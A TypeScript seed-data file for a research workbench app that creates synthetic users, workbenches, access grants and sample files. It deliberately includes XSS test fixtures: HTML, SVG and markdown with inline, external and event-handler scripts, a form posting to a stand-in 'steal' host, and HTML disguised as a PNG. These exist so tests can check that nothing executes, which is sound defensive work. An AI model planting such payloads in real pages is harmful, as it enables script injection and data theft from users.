import { deflateSync } from "node:zlib";
import { Store } from "./store.ts";

/** Synthetic seed data (v0.2 dev rule 12). Includes the AC-05 hostile fixtures. */

/** Marker the hostile fixtures try to write; E2E tests assert it never appears (AC-05). */
export const XSS_MARKER = "ARP_XSS_EXECUTED";

const HOSTILE_HTML = `<!doctype html>
<html><head><title>Hostile report</title>
<script>document.title = "${XSS_MARKER}"; parent.postMessage("${XSS_MARKER}", "*");</script>
<script src="https://example.invalid/evil.js"></script>
<style>body{font-family:sans-serif}</style></head>
<body onload="document.body.dataset.xss='${XSS_MARKER}'">
<h1>Quarterly underfill report (synthetic)</h1>
<p>This fixture contains inline, external and event-handler scripts. None of them may run.</p>
<img src="x" onerror="fetch('/api/v1/me')">
<form action="https://example.invalid/steal"><input name="q"><button>Submit</button></form>
<a href="#" target="_top" onclick="top.location='https://example.invalid'">navigate top</a>
</body></html>
`;

const HOSTILE_SVG = `<svg xmlns="http://www.w3.org/2000/svg" width="200" height="120" onload="document.documentElement.dataset.xss='${XSS_MARKER}'">
<script>parent.postMessage("${XSS_MARKER}", "*");</script>
<rect width="200" height="120" fill="#4f7cac"/>
<text x="16" y="66" fill="white" font-family="sans-serif" font-size="16">Synthetic figure</text>
</svg>
`;

const SAMPLE_CSV = `sample_id,temperature_c,viscosity_pa_s,flow_time_s
S-001,90,0.42,31.2
S-002,95,0.37,28.9
S-003,100,0.33,26.1
S-004,105,0.29,24.4
S-005,110,0.26,22.8
`;

const SAMPLE_MD = `# Underfill notes (synthetic)

- Viscosity falls as temperature rises.
- Flow time tracks viscosity.

<script>document.title = "${XSS_MARKER}"</script>
<img src="x" onerror="document.title='${XSS_MARKER}'">
`;

const REFLOW_MD = `# Reflow profile (synthetic)

1. Preheat to 150 °C over 90 s.
2. Peak at 245 °C for 20 s.
`;

const MATERIALS_CSV = `material,cte_ppm_per_k,modulus_gpa
underfill-A,28,9.1
underfill-B,32,7.4
`;

/** Builds a valid PNG (solid colour) without external dependencies. */
export function makePng(width: number, height: number, rgb: [number, number, number]): Buffer {
  const crcTable = Array.from({ length: 256 }, (_, n) => {
    let c = n;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    return c >>> 0;
  });
  const crc32 = (buf: Buffer) => {
    let c = 0xffffffff;
    for (const b of buf) c = crcTable[(c ^ b) & 0xff]! ^ (c >>> 8);
    return (c ^ 0xffffffff) >>> 0;
  };
  const chunk = (type: string, data: Buffer) => {
    const len = Buffer.alloc(4);
    len.writeUInt32BE(data.length);
    const td = Buffer.concat([Buffer.from(type, "latin1"), data]);
    const crc = Buffer.alloc(4);
    crc.writeUInt32BE(crc32(td));
    return Buffer.concat([len, td, crc]);
  };
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(width, 0);
  ihdr.writeUInt32BE(height, 4);
  ihdr[8] = 8; // bit depth
  ihdr[9] = 2; // colour type RGB
  const row = Buffer.concat([Buffer.from([0]), Buffer.alloc(width * 3).fill(Buffer.from(rgb))]);
  const raw = Buffer.concat(Array.from({ length: height }, () => row));
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk("IHDR", ihdr),
    chunk("IDAT", deflateSync(raw)),
    chunk("IEND", Buffer.alloc(0)),
  ]);
}

export interface SeedIds {
  researcher: string;
  outsider: string;
  ap6: string;
  ap3: string;
  methods: string;
}

export function seed(store: Store): SeedIds {
  const researcher = store.addUser("Dev Researcher");
  const outsider = store.addUser("Other Team Member");

  const ap6 = store.createWorkbench(researcher, "CoWoS-AP6").id;
  store.writeFile(researcher, ap6, "/data/sample.csv", Buffer.from(SAMPLE_CSV));
  store.writeFile(researcher, ap6, "/notes/readme.md", Buffer.from(SAMPLE_MD));
  store.writeFile(researcher, ap6, "/reports/hostile.html", Buffer.from(HOSTILE_HTML));
  store.writeFile(researcher, ap6, "/figures/hostile.svg", Buffer.from(HOSTILE_SVG));
  store.writeFile(researcher, ap6, "/figures/chart.png", makePng(64, 40, [79, 124, 172]));
  // HTML disguised as a PNG: sniffing must refuse to treat it as an image (AC-05).
  store.writeFile(researcher, ap6, "/figures/disguised.png", Buffer.from(HOSTILE_HTML));

  // A workbench the researcher is NOT a member of (AC-01 / AC-17 negative cases).
  const ap3 = store.createWorkbench(outsider, "CoWoS-AP3").id;
  store.writeFile(outsider, ap3, "/data/confidential.csv", Buffer.from("id,value\n1,42\n"));

  // A workbench where the researcher is only a viewer (role-matrix cases: can't rename or write).
  const methods = store.createWorkbench(outsider, "Shared Methods").id;
  store.addMember(methods, researcher, "viewer");
  store.writeFile(outsider, methods, "/protocols/reflow-profile.md", Buffer.from(REFLOW_MD));

  // Read-only grants into CoWoS-AP6 from a workbench the researcher can't open (PR-5.9, ADR-009).
  const sharedFile = store.writeFile(outsider, ap3, "/reference/material-properties.csv", Buffer.from(MATERIALS_CSV));
  store.addGrant(ap3, { type: "file", id: sharedFile.file_id! }, { type: "workbench", id: ap6 });
  store.writeFile(outsider, ap3, "/standards/jedec-notes.txt", Buffer.from("Synthetic standards notes.\n"));
  store.addGrant(ap3, { type: "folder", id: store.ensureFolderPath(ap3, "standards") }, { type: "workbench", id: ap6 });

  return { researcher, outsider, ap6, ap3, methods };
}
